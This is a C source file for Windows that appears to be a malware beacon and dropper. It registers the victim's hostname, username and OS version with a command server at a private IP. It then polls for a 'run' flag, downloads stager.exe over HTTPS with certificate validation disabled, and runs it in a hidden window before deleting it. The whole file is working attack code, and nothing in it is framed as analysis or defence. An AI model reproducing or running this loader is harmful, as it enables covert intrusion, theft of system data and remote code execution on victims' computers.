#define UNICODE
#include <windows.h>
#include <winhttp.h>
#include <stdio.h>

#pragma comment(lib, "winhttp.lib")

#define SERVER_HOST L"192.168.56.1"
#define SERVER_PORT 8443
#define POLL_INTERVAL_MS 2000
#define MAX_POLL_TIME_MS (30 * 1000)

// ------------------------------------------------------------
// Download and execute stager.exe
// ------------------------------------------------------------
BOOL download_and_run_stager()
{
    char temp_path[MAX_PATH];
    char exe_path[MAX_PATH];
    
    // Get temp directory
    GetTempPathA(MAX_PATH, temp_path);
    
    // Create unique filename
    GetTempFileNameA(temp_path, "stg", 0, exe_path);
    
    // Change extension to .exe
    strcat(exe_path, ".exe");
    
    HINTERNET hSession = WinHttpOpen(L"StagerDownloader/1.0",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     NULL, NULL, 0);
    if (!hSession)
        return FALSE;
    
    HINTERNET hConnect = WinHttpConnect(hSession, SERVER_HOST, SERVER_PORT, 0);
    if (!hConnect)
    {
        WinHttpCloseHandle(hSession);
        return FALSE;
    }
    
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", L"/download/stager.exe",
                                            NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest)
    {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return FALSE;
    }
    
    // Ignore certificate warnings
    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    
    if (!WinHttpSendRequest(hRequest, NULL, 0, NULL, 0, 0, 0))
        goto cleanup;
    
    if (!WinHttpReceiveResponse(hRequest, NULL))
        goto cleanup;
    
    // Create file
    HANDLE hFile = CreateFileA(exe_path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        goto cleanup;
    
    // Download and write to file
    BYTE buffer[8192];
    DWORD bytes_read, bytes_written;
    
    while (1)
    {
        if (!WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytes_read))
            break;
        
        if (bytes_read == 0)
            break;
        
        WriteFile(hFile, buffer, bytes_read, &bytes_written, NULL);
    }
    
    CloseHandle(hFile);
    
    // Execute the stager
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    
    if (CreateProcessA(exe_path, NULL, NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
    {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        
        // Delete temp file after a delay
        Sleep(2000);
        DeleteFileA(exe_path);
        
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return TRUE;
    }
    
cleanup:
    if (hFile != INVALID_HANDLE_VALUE)
        CloseHandle(hFile);
    
    if (hRequest)
        WinHttpCloseHandle(hRequest);
    if (hConnect)
        WinHttpCloseHandle(hConnect);
    if (hSession)
        WinHttpCloseHandle(hSession);
    
    return FALSE;
}

// ------------------------------------------------------------
// Collect basic system information
// ------------------------------------------------------------
void get_system_info(char *hostname, char *username, char *osver)
{
    DWORD size = 256;

    GetComputerNameA(hostname, &size);

    size = 256;
    GetUserNameA(username, &size);

    OSVERSIONINFOA vi;
    vi.dwOSVersionInfoSize = sizeof(OSVERSIONINFOA);
    GetVersionExA(&vi);

    sprintf(osver, "Windows %lu.%lu build %lu",
            vi.dwMajorVersion, vi.dwMinorVersion, vi.dwBuildNumber);
}

// ------------------------------------------------------------
// Perform HTTPS POST with JSON body
// ------------------------------------------------------------
BOOL https_post_json(LPCWSTR path, const char *json, char *out, DWORD outSize)
{
    BOOL result = FALSE;
    DWORD dwSize = 0;
    DWORD dwDownloaded = 0;

    HINTERNET hSession = WinHttpOpen(L"WinHTTP Client/1.0",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     NULL, NULL, 0);

    if (!hSession)
        return FALSE;

    HINTERNET hConnect = WinHttpConnect(hSession, SERVER_HOST, SERVER_PORT, 0);
    if (!hConnect)
        goto cleanup;

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", path,
                                            NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest)
        goto cleanup;

    // Ignore certificate warnings for self-signed local server
    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));

    // Send request
    if (!WinHttpSendRequest(hRequest,
                            L"Content-Type: application/json\r\n",
                            0,
                            (LPVOID)json,
                            (DWORD)strlen(json),
                            (DWORD)strlen(json),
                            0))
        goto cleanup;

    if (!WinHttpReceiveResponse(hRequest, NULL))
        goto cleanup;

    ZeroMemory(out, outSize);

    // Read response
    do
    {
        dwSize = 0;
        if (!WinHttpQueryDataAvailable(hRequest, &dwSize))
            break;
        if (dwSize == 0)
            break;

        char buffer[256];
        ZeroMemory(buffer, sizeof(buffer));

        if (!WinHttpReadData(hRequest, buffer, dwSize, &dwDownloaded))
            break;

        strncat(out, buffer, outSize - strlen(out) - 1);

    } while (dwSize > 0);

    result = TRUE;

cleanup:
    if (hRequest)
        WinHttpCloseHandle(hRequest);
    if (hConnect)
        WinHttpCloseHandle(hConnect);
    if (hSession)
        WinHttpCloseHandle(hSession);
    return result;
}

// ------------------------------------------------------------
// Perform HTTPS GET
// ------------------------------------------------------------
BOOL https_get(LPCWSTR path, char *out, DWORD outSize)
{
    BOOL result = FALSE;
    DWORD dwSize = 0, dwDownloaded = 0;

    HINTERNET hSession = WinHttpOpen(L"WinHTTP Client/1.0",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     NULL, NULL, 0);
    if (!hSession)
        return FALSE;

    HINTERNET hConnect = WinHttpConnect(hSession, SERVER_HOST, SERVER_PORT, 0);
    if (!hConnect)
        goto cleanup;

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path,
                                            NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest)
        goto cleanup;

    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0))
        goto cleanup;

    if (!WinHttpReceiveResponse(hRequest, NULL))
        goto cleanup;

    ZeroMemory(out, outSize);

    // Read
    do
    {
        dwSize = 0;
        if (!WinHttpQueryDataAvailable(hRequest, &dwSize))
            break;
        if (dwSize == 0)
            break;

        char buffer[256];
        ZeroMemory(buffer, sizeof(buffer));

        if (!WinHttpReadData(hRequest, buffer, dwSize, &dwDownloaded))
            break;

        strncat(out, buffer, outSize - strlen(out) - 1);

    } while (dwSize > 0);

    result = TRUE;

cleanup:
    if (hRequest)
        WinHttpCloseHandle(hRequest);
    if (hConnect)
        WinHttpCloseHandle(hConnect);
    if (hSession)
        WinHttpCloseHandle(hSession);
    return result;
}

// ------------------------------------------------------------
// Main
// ------------------------------------------------------------
int main()
{
    char hostname[256], username[256], osver[256];
    get_system_info(hostname, username, osver);

    char regJson[512];
    snprintf(regJson, sizeof(regJson),
             "{\"hostname\":\"%s\",\"username\":\"%s\",\"os_version\":\"%s\"}",
             hostname, username, osver);

    char response[1024];

    // REGISTER
    if (!https_post_json(L"/register", regJson, response, sizeof(response)))
    {
        printf("Registration failed.\n");
        return 1;
    }

    // Extract client_id
    char client_id[128] = {0};
    char *pos = strstr(response, "\"client_id\":\"");
    if (!pos)
    {
        printf("Invalid registration response.\n");
        return 1;
    }
    pos += strlen("\"client_id\":\"");
    char *end = strchr(pos, '"');
    if (!end)
    {
        printf("Invalid client_id format.\n");
        return 1;
    }
    strncpy(client_id, pos, end - pos);
    client_id[end - pos] = 0;

    printf("Registered as client_id=%s\n", client_id);

    // POLLING LOOP
    DWORD elapsed = 0;
    char pollPath[256];

    while (elapsed < MAX_POLL_TIME_MS)
    {

        swprintf((wchar_t *)pollPath, 256, L"/poll/%hs", client_id);

        ZeroMemory(response, sizeof(response));

        if (!https_get((LPCWSTR)pollPath, response, sizeof(response)))
        {
            printf("Polling failed.\n");
            return 1;
        }

        // Check run flag
        if (strstr(response, "\"run\":true") != NULL)
        {
            printf("Run command received, downloading stager...\n");

            if (download_and_run_stager())
            {
                printf("Stager executed successfully.\n");
            }
            else
            {
                printf("Failed to download/execute stager.\n");
                MessageBoxA(NULL, "Stager failed", "Error", MB_OK | MB_ICONERROR);
            }

            return 0;
        }

        Sleep(POLL_INTERVAL_MS);
        elapsed += POLL_INTERVAL_MS;
    }

    printf("Timeout waiting for run flag.\n");
    return 0;
}
